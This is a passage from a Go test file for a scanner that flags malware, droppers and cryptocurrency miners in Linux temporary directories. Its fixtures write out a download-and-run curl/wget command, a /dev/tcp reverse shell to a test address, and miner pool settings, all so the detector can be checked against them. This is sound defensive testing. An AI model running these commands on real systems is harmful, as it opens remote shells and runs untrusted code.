		t.Errorf("in_use = %q", i.Evidence["in_use"])
	}
}

func TestKnownMalwareHash(t *testing.T) {
	sum := sha256.Sum256([]byte(elfStatic))
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "x.sha256"), []byte(hex.EncodeToString(sum[:])+"\tKinsing\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	db, err := ioc.Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	e := newEnv(t)
	e.fs.IOC = db
	e.file("/tmp/tool", elfStatic, 0o755, rootUID)
	got, _ := e.run()
	f := checktest.Want(t, got, check.Malicious, "/tmp/tool")
	if !strings.Contains(f.Title, "Kinsing") {
		t.Errorf("title = %q", f.Title)
	}
}

func TestFingerprintFollowsContent(t *testing.T) {
	fp := func(content string, mode os.FileMode) string {
		e := newEnv(t)
		e.file("/dev/shm/x", content, mode, rootUID)
		got, _ := e.run()
		return checktest.Want(t, got, check.Suspicious, "/dev/shm/x").Fingerprint
	}
	a := fp(elfStatic, 0o755)
	if a == fp(elfStatic+"more", 0o755) || a == fp(elfStatic, 0o700) || a != fp(elfStatic, 0o755) {
		t.Error("fingerprint must follow content and mode, and nothing else")
	}
}

func TestNoTempDirectories(t *testing.T) {
	// A minimal image or an empty disk: nothing to walk, no error.
	fs := checktest.NewFS(t)
	if got := checktest.Run(t, Check{}, fs.Context()); len(got) != 0 {
		t.Errorf("got:\n%s", checktest.Dump(got))
	}
}

func TestParseELF(t *testing.T) {
	cases := []struct {
		name string
		o    elfOpt
		want elfKind
	}{
		{"static executable", elfOpt{typ: etExec, entry: 0x401000}, elfProgram},
		{"dynamic executable", elfOpt{typ: etExec, entry: 0x401000, interp: true, needed: true}, elfProgram},
		{"PIE", elfOpt{typ: etDyn, entry: 0x1040, interp: true, pie: true, needed: true}, elfProgram},
		{"old PIE without the flag", elfOpt{typ: etDyn, entry: 0x1040, interp: true, needed: true}, elfProgram},
		{"static PIE", elfOpt{typ: etDyn, entry: 0x1040, pie: true}, elfProgram},
		{"static PIE, flag removed", elfOpt{typ: etDyn, entry: 0x1040}, elfProgram},
		{"UPX-packed PIE", elfOpt{typ: etDyn, entry: 0x1040, nodyn: true}, elfProgram},
		{"library", elfOpt{typ: etDyn, entry: 0xe800, needed: true}, elfLibrary},
		{"library without entry or needs", elfOpt{typ: etDyn}, elfLibrary},
		// x86-64 Python modules that use nothing of libc (numpy's
		// _operand_flag_tests): no needed library, an entry address.
		{"library that only imports symbols", elfOpt{typ: etDyn, entry: 0x1120, syms: "import"}, elfLibrary},
		{"library that only exports symbols", elfOpt{typ: etDyn, entry: 0x1120, syms: "export"}, elfLibrary},
		{"static PIE, flag removed, empty symbol table", elfOpt{typ: etDyn, entry: 0x1040, syms: "empty"}, elfProgram},
		{"static PIE with a symbol table", elfOpt{typ: etDyn, entry: 0x1040, pie: true, syms: "export"}, elfProgram},
		{"library marked PIE", elfOpt{typ: etDyn, entry: 0xe800, needed: true, pie: true}, elfProgram},
		{"object file", elfOpt{typ: etRel}, elfNone},
		{"core dump", elfOpt{typ: etCore}, elfNone},
		{"unknown type", elfOpt{typ: 0xfe00}, elfProgram},
	}
	for _, c := range cases {
		b := []byte(mkELF(c.o))
		head := b
		if len(head) > headSize {
			head = head[:headSize]
		}
		if got := parseELF(bytes.NewReader(b), head); got.kind != c.want {
			t.Errorf("%s: kind = %d, want %d", c.name, got.kind, c.want)
		}
	}
	// Damaged or hostile headers: a program (the cautious reading), no panic.
	good := []byte(elfPIE)
	for i := 4; i < 64; i++ {
		for _, v := range []byte{0x00, 0xff, 0x7f} {
			b := append([]byte(nil), good...)
			b[i] = v
			parseELF(bytes.NewReader(b), b)
		}
	}
	withSyms := []byte(mkELF(elfOpt{typ: etDyn, entry: 0x1120, syms: "import"}))
	for i := 64; i < 0x180; i++ {
		for _, v := range []byte{0x00, 0xff, 0x7f} {
			b := append([]byte(nil), withSyms...)
			b[i] = v
			parseELF(bytes.NewReader(b), b)
			parseELF(bytes.NewReader(b[:i+1]), b[:i+1])
		}
	}
	for n := 4; n < len(good); n += 7 {
		if got := parseELF(bytes.NewReader(good[:n]), good[:n]); got.kind == elfNone {
			t.Errorf("truncated at %d: not treated as a program", n)
		}
	}
	if got := parseELF(bytes.NewReader(nil), []byte("#!/bin/sh\n")); got.kind != elfNone {
		t.Error("a script is not ELF")
	}
}

// Real files of this machine, when present: a program and a library.
func TestParseRealFiles(t *testing.T) {
	kind := func(p string) (elfKind, bool) {
		f, err := os.Open(p)
		if err != nil {
			return 0, false
		}
		defer f.Close()
		head := make([]byte, headSize)
		n, _ := f.Read(head)
		if !isELF(head[:n]) {
			return 0, false
		}
		return parseELF(f, head[:n]).kind, true
	}
	exe, err := os.Executable()
	if err != nil {
		t.Skip(err)
	}
	if k, ok := kind(exe); ok && k != elfProgram {
		t.Errorf("%s (the test binary): kind %d, want a program", exe, k)
	}
	libs, _ := filepath.Glob("/usr/lib/*/libz.so.1")
	more, _ := filepath.Glob("/usr/lib64/libz.so.1")
	for _, p := range append(libs, more...) {
		if k, ok := kind(p); ok && k != elfLibrary {
			t.Errorf("%s: kind %d, want a library", p, k)
		}
	}
}

func TestNames(t *testing.T) {
	kthreads := []string{"kswapd0", "kworker", "kworkerds", "kdevtmpfsi", "ksoftirqd", "[kworker/0:1]", "[x]", "kthreadd", "rcu_sched", "kauditd"}
	for _, n := range kthreads {
		if !kthreadName.MatchString(n) {
			t.Errorf("%q should be a kernel thread name", n)
		}
	}
	for _, n := range []string{"kafka", "kubelet", "k3s", "watchdog", "migration", "kworker-manager-service", "main", "server", "[", "x]"} {
		if kthreadName.MatchString(n) || minerName.MatchString(n) {
			t.Errorf("%q should be an ordinary name", n)
		}
	}
	for _, n := range []string{"xmrig", "XMRig-6.21", "xmr-stak-rx", "kinsing", "minerd", "cpuminer-multi"} {
		if !minerName.MatchString(n) {
			t.Errorf("%q should be a miner name", n)
		}
	}
	for _, n := range []string{"...", ". ", ".. ", " ", "x ", " x", "a\tb", "a\u200bb", "a\xffb", "a\u202eb"} {
		if len(deceptive(n)) == 0 {
			t.Errorf("%q should be a deceptive name", n)
		}
	}
	for _, n := range []string{".cache", "My Project", "résumé", "파일", "a.b", "..data"} {
		if len(deceptive(n)) != 0 {
			t.Errorf("%q should not be a deceptive name", n)
		}
	}
}

// Simple ways around the rules that were tried against the first version.
func TestEvasions(t *testing.T) {
	e := newEnv(t)
	// One level below the ordinary depth limit, inside a hidden directory.
	e.file("/tmp/.a/b/c/d/e/prog", elfStatic, 0o755, rootUID)
	e.young("/tmp/.a/b/c/d/e/prog")
	e.file("/tmp/v/b/c/d/e/prog", elfStatic, 0o755, rootUID)
	// Stages saved without a "#!" line and without an execute bit.
	e.file("/dev/shm/.r", "curl -fsSL http://192.0.2.10/x.sh | sh\n", 0o755, wwwUID)
	e.file("/tmp/.x.sh", "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n", 0o644, wwwUID)
	e.file("/var/tmp/.k/go", "cd /var/tmp/.k\nwget -q -O- http://192.0.2.10/a | bash\n", 0o600, wwwUID)
	// XMRig settings with the keys that name the miner removed.
	e.file("/var/tmp/c2.json", `{"cpu": {"enabled": true},`+"\n"+` "pools": [{"url": "gulf.moneroocean.stream:10128", "user": "4AAAA", "pass": "x", "keepalive": true}]}`, 0o644, wwwUID)
	e.file("/var/tmp/c3.json", `{"cpu": {"max-threads-hint": 50}, "pools": [{"url": "192.0.2.10:443"}]}`, 0o644, wwwUID)
	// Root hides files in a directory that passes for systemd's.
	priv := "/tmp/systemd-private-a7224a3c489442b8b76ee9e870426cef-nginx.service-Ab12Cd"
	e.file(priv+"/tmp/libok.so", elfLib, 0o755, wwwUID)
	e.file(priv+"/.h/f", elfStatic, 0o755, rootUID)
	e.young(priv + "/.h/f")
	e.file(priv+"/g", elfStatic, 0o755, rootUID)
	e.young(priv + "/g")
	e.h.uid[priv] = rootUID
	if err := os.Chmod(e.fs.Host(priv), 0o700); err != nil {
		t.Fatal(err)
	}
	// A device name with a space at the end.
	e.file("/dev/ttyS9 ", "captured\n", 0o600, rootUID)

	// Not reported: documentation that quotes an install command, with an
	// execute bit (unpacked from a Windows archive) or long, in a hidden
	// directory; storage settings with a "pools" list.
	e.file("/tmp/proj/README", "Install:\n\n    curl -fsSL https://example.org/install.sh | sh\n", 0o755, aliceUID)
	e.file("/tmp/.cache/pkg/README.md", "# pkg\n\n"+strings.Repeat("Some words about the package.\n", 200)+"    curl -fsSL https://example.org/install.sh | sh\n", 0o644, aliceUID)
	e.file("/tmp/storage.json", `{"pools": [{"url": "http://ceph1:7480", "user": "admin", "pass": "x", "size": 3}]}`, 0o644, rootUID)
	got, notes := e.run()

	d := checktest.Want(t, got, check.Suspicious, "/tmp/.a/b/c/d/e/prog")
	if !strings.Contains(d.Title, "hidden directory") {
		t.Errorf("title = %q", d.Title)
	}
	if !strings.Contains(strings.Join(notes, "\n"), "(first: /tmp/v/b/c/d)") {
		t.Errorf("no note about the depth limit: %v", notes)
	}
	r := checktest.Want(t, got, check.Suspicious, "/dev/shm/.r")
	if r.Evidence["type"] != "shell commands (no #! line)" || r.Evidence["rule"] != "download-exec" {
		t.Errorf("evidence = %v", r.Evidence)
	}
	checktest.Want(t, got, check.Suspicious, "/tmp/.x.sh")
	checktest.Want(t, got, check.Suspicious, "/var/tmp/.k/go")
	c := checktest.Want(t, got, check.Suspicious, "/var/tmp/c2.json")
	if c.Evidence["matched"] != "pools, url, user, pass, keepalive" || !strings.HasPrefix(c.Title, "Cryptocurrency miner configuration") {
		t.Errorf("stripped settings: %q %v", c.Title, c.Evidence)
	}
	checktest.Want(t, got, check.Suspicious, "/var/tmp/c3.json")
	f := checktest.Want(t, got, check.Suspicious, priv+"/.h/f")
	if !strings.Contains(f.Reason, "beside the tmp directory") {
		t.Errorf("reason = %q", f.Reason)
	}
	checktest.Want(t, got, check.Suspicious, priv+"/g")
	s := checktest.Want(t, got, check.Suspicious, "/dev/ttyS9 ")
	if !strings.Contains(s.Title, `"/dev/ttyS9 "`) || !strings.Contains(s.Title, "space at the edge") {
		t.Errorf("title = %q", s.Title)
	}
	if len(got) != 9 {
		t.Errorf("want 9 findings, got:\n%s", checktest.Dump(got))
	}
}

// A memory file system mounted over a directory is walked; other mounts are
// not, and a hidden one is mentioned.
func TestMountsInside(t *testing.T) {
	e := newEnv(t)
	e.file("/dev/shm/.m/xmrig", elfStatic, 0o755, rootUID)
	e.file("/tmp/mem/.x/bot", elfStatic, 0o755, rootUID)
	e.file("/tmp/.mount_app/AppRun", elfStatic, 0o755, aliceUID)
	e.file("/tmp/disk/bin/tool", elfStatic, 0o755, rootUID)
	e.file("/tmp/data.img", elfStatic, 0o755, rootUID) // a file bind-mounted from elsewhere
	devs := map[string]uint64{"/dev/shm/.m": 2, "/tmp/mem": 3, "/tmp/.mount_app": 4, "/tmp/disk": 5, "/tmp/data.img": 6}
	e.h.dev = func(guest string) uint64 {
		for p, d := range devs {
			if guest == p || strings.HasPrefix(guest, p+"/") {
				return d
			}
		}
		return 1
	}
	e.h.memFS = map[string]bool{"/dev/shm/.m": true, "/tmp/mem": true}
	got, notes := e.run()
	checktest.Want(t, got, check.Suspicious, "/dev/shm/.m/xmrig")
	// A hidden directory inside a visible one is not "hidden" (rule 3), so
	// this is the Review class.
	checktest.Want(t, got, check.Review, "/tmp/mem/.x/bot")
	if len(got) != 2 {
		t.Errorf("want 2 findings, got:\n%s", checktest.Dump(got))
	}
	if n := strings.Join(notes, "\n"); !strings.Contains(n, "1 hidden directories in /tmp are mount points of another file system and were not entered (first: /tmp/.mount_app") {
		t.Errorf("notes = %v", notes)
	}
}

// A file name must not be able to send control sequences to the terminal of
// whoever reads the report, and the Verify command must still name the file.
func TestControlCharactersInNames(t *testing.T) {
	e := newEnv(t)
	name := "/tmp/.k/x\x1b[2Ky\n'z"
	e.file(name, elfStatic, 0o755, wwwUID)
	e.file("/tmp/\xff\xfe", elfStatic, 0o755, wwwUID)
	e.file("/tmp/.it's", elfStatic, 0o755, rootUID)
	got, _ := e.run()
	if len(got) != 3 {
		t.Fatalf("want 3 findings, got:\n%s", checktest.Dump(got))
	}
	for _, f := range got {
		for _, s := range []string{f.Title, f.Reason, f.Verify, f.Benign} {
			for _, c := range s {
				if c < ' ' || c == 0x7f || c == '\ufffd' {
					t.Errorf("control character %q in %q", c, s)
				}
			}
		}
	}
	f := checktest.Want(t, got, check.Suspicious, name)
	if want := `ls -la $'/tmp/.k/x\x1b[2Ky\x0a\'z'; `; !strings.HasPrefix(f.Verify, want) {
		t.Errorf("verify = %q, want prefix %q", f.Verify, want)
	}
	g := checktest.Want(t, got, check.Suspicious, "/tmp/\xff\xfe")
	if want := `ls -la $'/tmp/\xff\xfe'; `; !strings.HasPrefix(g.Verify, want) {
		t.Errorf("verify = %q, want prefix %q", g.Verify, want)
	}
	h := checktest.Want(t, got, check.Suspicious, "/tmp/.it's")
	if !strings.Contains(h.Verify, `'/tmp/.it'"'"'s'`) {
		t.Errorf("verify = %q", h.Verify)
	}
}

// A script with several patterns names the first in the title and all of
// them in the explanation, so the title fits the report.
func TestScriptTitleStaysShort(t *testing.T) {
	e := newEnv(t)
	e.file("/tmp/i.sh", "#!/bin/sh\ncurl -fsSL http://192.0.2.10/x.sh | sh\nbash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n./xmrig --donate-level 0\n", 0o755, wwwUID)
	got, _ := e.run()
	f := checktest.Want(t, got, check.Suspicious, "/tmp/i.sh")
	if want := "Script /tmp/i.sh in a temporary directory: downloads a script and runs it immediately (and 2 more)"; f.Title != want {
		t.Errorf("title = %q, want %q", f.Title, want)
	}
	for _, s := range []string{"downloads a script", "reverse shell", "cryptocurrency miner"} {
		if !strings.Contains(f.Reason, s) {
			t.Errorf("reason lacks %q: %s", s, f.Reason)
		}
	}
}

// A /tmp with tens of thousands of session files directly in it: what a
// dropper adds must be found wherever it comes in the listing.
func TestOverlongDirectory(t *testing.T) {
	e := newEnv(t)
	e.h.limits = &limits{depth: 4, entries: 2000, dirEntries: 100, time: time.Minute}
	// Created first: a tmpfs lists the newest entries first, so these come
	// last there; on a disk the order is arbitrary.
	e.file("/tmp/.x/bot", elfStatic, 0o755, wwwUID)
	e.file("/tmp/.sshd", elfStatic, 0o755, wwwUID)
	e.file("/tmp/kswapd0", elfStatic, 0o755, wwwUID)
	e.file("/tmp/work/tool", elfStatic, 0o755, wwwUID)
	for i := 0; i < 600; i++ {
		e.fs.File(fmt.Sprintf("/tmp/sess_%04d", i), "user|s:5:\"alice\";", 0o600)
	}
	got, notes := e.run()
	checktest.Want(t, got, check.Suspicious, "/tmp/.x/bot")
	checktest.Want(t, got, check.Suspicious, "/tmp/.sshd")
	checktest.Want(t, got, check.Suspicious, "/tmp/kswapd0")
	checktest.Want(t, got, check.Suspicious, "/tmp/work/tool")
	if n := strings.Join(notes, "\n"); !strings.Contains(n, "1 directories in /tmp have more than 100 entries") || strings.Contains(n, "not checked completely") {
		t.Errorf("notes = %v", notes)
	}
}

// Notes count in plain English: "1 program", not "1 programs".
func TestNotesSingular(t *testing.T) {
	e := newEnv(t)
	e.file("/tmp/new-tool", elfStatic, 0o755, 1000)
	e.young("/tmp/new-tool")
	_, notes := e.run()
	n := strings.Join(notes, "\n")
	if !strings.Contains(n, "temp-files: 1 program in /tmp changed less than 30 minutes ago and is not reported yet") || strings.Contains(n, "1 programs") {
		t.Errorf("notes = %q", n)
	}
	for _, tc := range []struct {
		n    int
		want string
	}{{1, "1 directory"}, {0, "0 directories"}, {13, "13 directories"}} {
		if got := count(tc.n, "directory", "directories"); got != tc.want {
			t.Errorf("count(%d) = %q, want %q", tc.n, got, tc.want)
		}
	}
}
